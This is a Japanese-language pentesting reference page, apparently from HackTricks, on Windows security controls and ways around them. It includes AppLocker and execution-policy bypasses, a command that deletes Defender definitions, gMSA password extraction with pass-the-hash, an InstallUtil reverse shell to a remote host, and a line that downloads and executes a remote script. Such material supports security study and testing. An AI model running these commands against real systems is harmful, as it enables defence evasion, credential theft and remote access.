# <span class="translation-source-anchor" id="windows-security-controls"></span>Windowsのセキュリティ制御

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="applocker-policy"></span>AppLocker ポリシー

アプリケーションの許可リストとは、システム上に存在し、実行を許可される承認済みソフトウェアアプリケーションまたは実行可能ファイルの一覧です。組織固有のビジネスニーズに合わない有害なマルウェアや未承認ソフトウェアから環境を保護することを目的としています。

[AppLocker](https://docs.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/applocker/what-is-applocker)は Microsoft の**アプリケーション許可リストソリューション**であり、システム 管理者が**ユーザーが実行できるアプリケーションやファイル**を制御できます。実行可能ファイル、スクリプト、Windows インストーラーファイル、DLL、パッケージアプリ、パッケージアプリのインストーラーを**きめ細かく制御**できます。\
組織では、**cmd.exe と PowerShell.exe をブロック**し、特定のディレクトリへの書き込みアクセスを制限することがよくありますが、**これらはすべて回避可能**です。

### <span class="translation-source-anchor" id="check"></span>確認

ブラックリスト／ホワイトリストに登録されているファイル／拡張子を確認する：

```bash
Get-ApplockerPolicy -Effective -xml

Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

$a = Get-ApplockerPolicy -effective
$a.rulecollections
```

このレジストリパスには AppLocker によって適用される構成とポリシーが含まれており、システムで現在適用されているルール一式を確認できます。

- `HKLM\Software\Policies\Microsoft\Windows\SrpV2`

### <span class="translation-source-anchor" id="bypass"></span>バイパス

- AppLocker ポリシーを回避するために使える**書き込み可能なフォルダー**：AppLocker が`C:\Windows\System32`または`C:\Windows`内のあらゆるものの実行を許可している場合、**書き込み可能なフォルダー**を利用して**これを回避**できます。

```
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys
C:\Windows\System32\spool\drivers\color
C:\Windows\Tasks
C:\windows\tracing
```

- 一般に**信頼されている** [**「LOLBAS」の**](https://lolbas-project.github.io/)バイナリも、AppLocker の回避に役立つ場合があります。
- **不適切に記述されたルールも回避される可能性があります**
  - たとえば、**`<FilePathCondition Path="%OSDRIVE%*\allowed*"/>`**、任意の場所に`allowed`という名前の**フォルダー**を作成すれば、実行が許可されます。
  - 組織では、**`%System32%\WindowsPowerShell\v1.0\powershell.exe`実行ファイルのブロック**に重点を置くこともよくありますが、**その他**の[**PowerShell 実行ファイルの場所**](https://www.powershelladmin.com/wiki/PowerShell_Executables_File_System_Locations)、たとえば`%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe`や`PowerShell_ISE.exe`を見落としがちです。
- システムへの負荷が増えることや、問題が起きないことを確認するために多くのテストが必要になることから、**DLL の強制適用が有効になっていることはほとんどありません**。そのため、**DLL をバックドアとして使えば AppLocker を回避できます**。
- [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick)または[**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick)を使うと、任意のプロセスで**PowerShell**コードを実行し、AppLocker を回避できます。詳細はこちら：[https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)。<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="credentials-storage"></span>認証情報の保存場所

### <span class="translation-source-anchor" id="security-accounts-manager-sam"></span>Security Accounts Manager（SAM）

このファイルにはローカルの認証情報が保存されており、パスワードはハッシュ化されています。

### <span class="translation-source-anchor" id="local-security-authority-lsa---lsass"></span>Local Security Authority（LSA）- LSASS

**資格情報**（ハッシュ化済み）は、シングルサインオンのため、このサブシステムの**メモリ**に**保存**されます。\
**LSA**は、ローカルの**セキュリティポリシー**（パスワードポリシー、ユーザー権限など）、**認証**、**アクセストークン**などを管理します。\
LSAは、ローカルログインの場合は**SAM**ファイル内で入力された資格情報を**確認**し、ドメインユーザーを認証するために**ドメインコントローラー**と**通信**します。

**資格情報**は**LSASSプロセス**内に**保存**されます。Kerberosチケット、NTおよびLMのハッシュ、容易に復号できるパスワードなどです。

### <span class="translation-source-anchor" id="lsa-secrets"></span>LSAシークレット

LSAは、次のような資格情報をディスクに保存することがあります。

- Active Directoryのコンピューターアカウントのパスワード（ドメインコントローラーに接続できない場合）。
- Windowsサービスアカウントのパスワード
- スケジュールされたタスクのパスワード
- その他（IISアプリケーションのパスワードなど）

### NTDS.dit

これはActive Directoryのデータベースです。ドメインコントローラーにのみ存在します。

## Defender

[**Microsoft Defender**](https://en.wikipedia.org/wiki/Microsoft_Defender)は、Windows 10およびWindows 11、ならびに一部のWindows Serverバージョンで利用できるウイルス対策ソフトウェアです。**`WinPEAS`** などの一般的なペンテストツールを**ブロック**します。ただし、こうした保護を**回避する方法**はあります。

### <span class="translation-source-anchor" id="check-1"></span>確認

**Defender**の**状態**を確認するには、PSコマンドレット **`Get-MpComputerStatus`** を実行します（有効かどうかを確認するには、**`RealTimeProtectionEnabled`** の値を確認します）。

<pre class="language-powershell"><code class="lang-powershell">PS C:\> Get-MpComputerStatus

[...]
AntispywareEnabled              : True
AntispywareSignatureAge         : 1
AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM
AntispywareSignatureVersion     : 1.323.392.0
AntivirusEnabled                : True
[...]
NISEnabled                      : False
NISEngineVersion                : 0.0.0.0
[...]
<strong>RealTimeProtectionEnabled       : True
</strong>RealTimeScanDirection           : 0
PSComputerName                  :
</code></pre>

列挙するには、次のコマンドを実行することもできます。

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List
wmic /namespace:\\root\securitycenter2 path antivirusproduct
sc query windefend

#Delete all rules of Defender (useful for machines without internet access)
"C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

## <span class="translation-source-anchor" id="encrypted-file-system-efs"></span>暗号化ファイルシステム（EFS）

EFSは、**対称鍵**（**ファイル暗号化キー（FEK）**）を使用してファイルを暗号化し、保護します。この鍵はユーザーの**公開鍵**で暗号化され、暗号化されたファイルの$EFS**代替データストリーム**内に保存されます。復号が必要な場合、ユーザーのデジタル証明書に対応する**秘密鍵**を使用して、$EFSストリームからFEKを復号します。詳しい情報は[こちら](https://en.wikipedia.org/wiki/Encrypting_File_System)をご覧ください。

**ユーザーの操作を介さない復号のシナリオ**には、次のものがあります。

- ファイルやフォルダーを[FAT32](https://en.wikipedia.org/wiki/File_Allocation_Table)などのEFS非対応ファイルシステムに移動すると、自動的に復号されます。
- SMB/CIFSプロトコル経由でネットワーク上に送信される暗号化ファイルは、送信前に復号されます。

この暗号化方式では、所有者は暗号化ファイルに**透過的にアクセス**できます。ただし、所有者のパスワードを変更してログインするだけでは、復号できません。

**要点**：

- EFSでは対称鍵FEKが使用され、ユーザーの公開鍵で暗号化されます。
- 復号にはユーザーの秘密鍵を使用してFEKにアクセスします。
- FAT32へのコピーやネットワーク経由の送信など、特定の条件下では自動的に復号されます。
- 暗号化ファイルには、所有者が追加の操作なしでアクセスできます。

### <span class="translation-source-anchor" id="check-efs-info"></span>EFS情報を確認する

次のパスが存在するか確認して、**ユーザー**がこの**サービス**を**使用した**ことがあるか確認します。`C:\users\<username>\appdata\roaming\Microsoft\Protect`

cipher /c \<file>を使って、ファイルに**アクセス**できる**ユーザー**を確認します。\
フォルダー内で`cipher /e`と`cipher /d`を使うと、すべてのファイルを**暗号化**および**復号**することもできます。

### <span class="translation-source-anchor" id="decrypting-efs-files"></span>EFSファイルの復号

#### <span class="translation-source-anchor" id="being-authority-system"></span>SYSTEM権限になる

この方法では、ホスト内で**被害ユーザー**の**プロセス**が**実行中**である必要があります。その場合、`meterpreter`セッションを使って、ユーザーのプロセスのトークンを偽装できます（`incognito`の`impersonate_token`）。または、ユーザーのプロセスに`migrate`するだけでもかまいません。

#### <span class="translation-source-anchor" id="knowing-the-users-password"></span>ユーザーのパスワードが分かっている場合

Mimikatzのドキュメントでは、ユーザーの証明書／秘密鍵のデータをインポートし、パスワードが分かっている場合にEFSで保護されたファイルを復号する方法が説明されています。<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="group-managed-service-accounts-gmsa"></span>グループ管理サービスアカウント（gMSA）

Microsoftは、ITインフラストラクチャにおけるサービスアカウントの管理を簡素化するため、**グループ管理サービスアカウント（gMSA）** を開発しました。「**パスワードを無期限にする**」設定が有効になっていることが多い従来のサービスアカウントとは異なり、gMSAはより安全で管理しやすいソリューションです。

- **パスワードの自動管理**：gMSAでは、複雑な240文字のパスワードが使用され、ドメインまたはコンピューターのポリシーに従って自動的に変更されます。この処理はMicrosoftのキー配布サービス（KDC）が行うため、手動でパスワードを更新する必要はありません。
- **セキュリティの強化**：これらのアカウントはロックアウトされず、対話型ログインにも使用できないため、セキュリティが強化されます。
- **複数ホストのサポート**：gMSAは複数のホスト間で共有できるため、複数のサーバーで実行されるサービスに最適です。
- **スケジュールされたタスクの実行機能**：管理サービスアカウントとは異なり、gMSAはスケジュールされたタスクの実行をサポートします。
- **SPN管理の簡素化**：コンピューターのsAMaccount情報またはDNS名に変更があると、システムがサービスプリンシパル名（SPN）を自動的に更新するため、SPNの管理が簡素化されます。

gMSAのパスワードはLDAPプロパティ _**msDS-ManagedPassword**_ に保存され、ドメインコントローラー（DC）によって30日ごとに自動的にリセットされます。このパスワードは、[MSDS-MANAGEDPASSWORD_BLOB](https://docs.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e)として知られる暗号化データブロブで、承認された管理者と、gMSAがインストールされているサーバーのみが取得できます。これにより安全な環境が確保されます。この情報にアクセスするには、LDAPSなどのセキュアな接続を使用するか、「Sealing & Secure」で接続を認証する必要があります。

![gMSAパスワードを取得するためのNTLM認証のリレー](../../images/asd1.png)<sup>[[1]](#references)</sup>

このパスワードは[**GMSAPasswordReader**](https://github.com/rvazarkar/GMSAPasswordReader)で読み取れます **：**<sup>[[2]](#references)</sup>

```
/GMSAPasswordReader --AccountName jkohler
```

[**詳しくは、アーカイブされた元の調査資料をご覧ください**](https://web.archive.org/web/20200724233424/https://cube0x0.github.io/Relaying-for-gMSA/)。<sup>[[1]](#references)</sup>

同じ調査資料では、中継されたプリンシパルに`msDS-ManagedPassword`の読み取り権限がある場合、**NTLMリレー攻撃**によって**gMSAパスワード**を取得する方法も説明しています。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="abusing-acl-chaining-to-read-gmsa-managed-password-genericall---readgmsapassword"></span>ACLの連鎖を悪用してgMSAの管理対象パスワードを読み取る（GenericAll -> ReadGMSAPassword）

多くの環境では、設定ミスのあるオブジェクトACLを悪用することで、低権限ユーザーがDCを侵害せずにgMSAのシークレットへと侵入できます：<sup>[[3]](#references)</sup>

- 自分が制御できるグループ（例：GenericAll/GenericWriteを利用）が、gMSAに対する`ReadGMSAPassword`権限を付与されています。
- そのグループに自分を追加すると、LDAP経由でgMSAの`msDS-ManagedPassword`ブロブを読み取る権限を継承し、使用可能なNTLM認証情報を導出できます。

典型的な手順：

1) BloodHoundで経路を特定し、足掛かりとなるプリンシパルをOwnedとしてマークします。次のようなエッジを探してください：
   - GroupA GenericAll → GroupB；GroupB ReadGMSAPassword → gMSA

2) 自分が制御できる中間グループに自分を追加します（bloodyADを使用する例）：

```bash
bloodyAD --host <DC.FQDN> -d <domain> -u <user> -p <pass> add groupMember <GroupWithReadGmsa> <user>
```

3) LDAP経由でgMSAの管理対象パスワードを読み取り、NTLMハッシュを導出します。NetExecは`msDS-ManagedPassword`の抽出とNTLMへの変換を自動化します：

```bash
# Shows PrincipalsAllowedToReadPassword and computes NTLM automatically
netexec ldap <DC.FQDN> -u <user> -p <pass> --gmsa
# Account: mgtsvc$  NTLM: edac7f05cded0b410232b7466ec47d6f
```

4) NTLMハッシュを使ってgMSAとして認証します（平文パスワードは不要です）。アカウントがRemote Management Usersに属していれば、WinRMをそのまま利用できます：

```bash
# SMB / WinRM as the gMSA using the NT hash
netexec smb   <DC.FQDN> -u 'mgtsvc$' -H <NTLM>
netexec winrm <DC.FQDN> -u 'mgtsvc$' -H <NTLM>
```

Notes:
- `msDS-ManagedPassword`をLDAPで読み取るには、シーリング（例：LDAPSまたは署名＋シーリング）が必要です。ツールが自動的に処理します。
- gMSAにはWinRMなどのローカル権限が付与されていることがよくあります。横方向の移動を計画する際は、グループメンバーシップ（例：Remote Management Users）を確認してください。
- NTLMを自分で計算するためにブロブだけが必要な場合は、MSDS-MANAGEDPASSWORD_BLOBの構造を参照してください。

もう一つのACL経路は、gMSAオブジェクト自体への書き込み権限です。`msDS-GroupMSAMembership`は、どのプリンシパルが管理対象パスワードを取得できるかを決定するために使用されるセキュリティ記述子です。そのスキーマ GUID は `888eedd6-ce04-df40-b462-b8a50e41ba38` です。自分が制御できるグループに、その属性に対する正確な `WriteProperty` ACE があれば、読み取り可能なユーザーの一覧を変更する手段になり得ます。ただし、すでに読み取り可能なユーザーとして登録されていることとは異なります。この方法が使えると判断する前に、DACL 全体、拒否 ACE と継承 ACE、および実効アクセス許可を確認してください。新たにグループに追加された場合は、パスワードの読み取りを試みる前にトークンまたはセッションを更新する必要もあります。<sup>[[7]](#references)</sup>



## LAPS

**ローカル管理者パスワード ソリューション（LAPS）** は、[Microsoft](https://www.microsoft.com/en-us/download/details.aspx?id=46899) からダウンロードでき、ローカル Administrator のパスワードを管理できます。これらのパスワードは、**ランダムに生成**され、それぞれ異なり、**定期的に変更**され、Active Directory に一元的に保存されます。これらのパスワードへのアクセスは、ACL によって許可されたユーザーに制限されています。十分なアクセス許可が付与されていれば、ローカル管理者のパスワードを読み取ることができます。


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

## <span class="translation-source-anchor" id="ps-constrained-language-mode"></span>PS 制約付き言語モード

PowerShell の[**制約付き言語モード**](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/)では、PowerShell を効果的に使用するために必要な機能の多くが**制限されます**。たとえば、COM オブジェクトがブロックされ、承認済みの .NET 型のみが許可されるほか、XAML ベースのワークフローや PowerShell クラスなども制限されます。

### <span class="translation-source-anchor" id="check-2"></span>**確認**

```bash
$ExecutionContext.SessionState.LanguageMode
#Values could be: FullLanguage or ConstrainedLanguage
```

### <span class="translation-source-anchor" id="bypass-1"></span>バイパス

```bash
#Easy bypass
Powershell -version 2
```

現在の Windows バージョンでは、この回避策は機能しませんが、[**PSByPassCLM**](https://github.com/padovah4ck/PSByPassCLM) を使用できます。\
**コンパイルするには、** **次の手順が必要な場合があります：** _**参照の追加**_ -> _参照_ ->_参照_ -> `C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0\31bf3856ad364e35\System.Management.Automation.dll` さらに、**プロジェクトを .Net4.5 に変更します**。

#### <span class="translation-source-anchor" id="direct-bypass"></span>直接的な回避方法：

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /U c:\temp\psby.exe
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>リバースシェル：

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /revshell=true /rhost=10.10.13.206 /rport=443 /U c:\temp\psby.exe
```

[**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) または [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) を使うと、任意のプロセス内で PowerShell コードを**実行**し、制約付きモードを回避できます。詳しくは、こちらを確認してください：[https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)。<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="ps-execution-policy"></span>PS 実行ポリシー

既定では **Restricted（制限）** に設定されています。このポリシーを回避する主な方法：

```bash
1º Just copy and paste inside the interactive PS console
2º Read en Exec
Get-Content .runme.ps1 | PowerShell.exe -noprofile -
3º Read and Exec
Get-Content .runme.ps1 | Invoke-Expression
4º Use other execution policy
PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1
5º Change users execution policy
Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted
6º Change execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process
7º Download and execute:
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')"
8º Use command switch
Powershell -command "Write-Host 'My voice is my passport, verify me.'"
9º Use EncodeCommand
$command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

詳しくは[こちら](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="security-support-provider-interface-sspi"></span>セキュリティ サポート プロバイダー インターフェイス（SSPI）

ユーザーの認証に使用できる API です。

SSPI は、通信する 2 台のマシンに適切な認証プロトコルを選択し、利用可能な場合は Kerberos を優先します。これらのプロトコルは、Windows に DLL としてインストールされるセキュリティ サポート プロバイダー（SSP）によって実装されます。ネゴシエートされたプロバイダーは、両方のピアでサポートされている必要があります。

### <span class="translation-source-anchor" id="main-ssps"></span>主な SSP

- **Kerberos**：優先されるプロトコル
  - %windir%\Windows\System32\kerberos.dll
- **NTLMv1** と **NTLMv2**：互換性のため
  - %windir%\Windows\System32\msv1_0.dll
- **Digest**：Web サーバーと LDAP で使用。パスワードは MD5 ハッシュ形式
  - %windir%\Windows\System32\Wdigest.dll
- **Schannel**：SSL と TLS
  - %windir%\Windows\System32\Schannel.dll
- **Negotiate**：使用するプロトコル（Kerberos または NTLM）のネゴシエーションに使われます。既定では Kerberos が選択されます。
  - %windir%\Windows\System32\lsasrv.dll

#### <span class="translation-source-anchor" id="the-negotiation-could-offer-several-methods-or-only-one"></span>ネゴシエーションでは、複数の方法が提示される場合も、1 つだけ提示される場合もあります。

<a id="uac"></a>

## <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC - ユーザー アカウント制御

[ユーザー アカウント制御（UAC）](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works)は、**昇格された操作に対する同意プロンプト**を表示する機能です。


{{#ref}}
uac-user-account-control.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [gMSA のリレー – cube0x0（Internet Archive）](https://web.archive.org/web/20200724233424/https://cube0x0.github.io/Relaying-for-gMSA/)
- [2] [GMSAPasswordReader](https://github.com/rvazarkar/GMSAPasswordReader)
- [3] [HTB Sendai – 0xdf：権限チェーンを利用した WinRM 経由の gMSA](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [4] [darthsidious – AppLocker と PowerShell の制約付き言語モードを回避する](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)
- [5] [NetSPI – PowerShell の実行ポリシーを回避する 15 の方法](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)
- [6] [方法 ～ EFS ファイルを復号する](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files)
- [7] [Microsoft - ms-DS-GroupMSAMembership 属性](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)

{{#include ../../banners/hacktricks-training.md}}
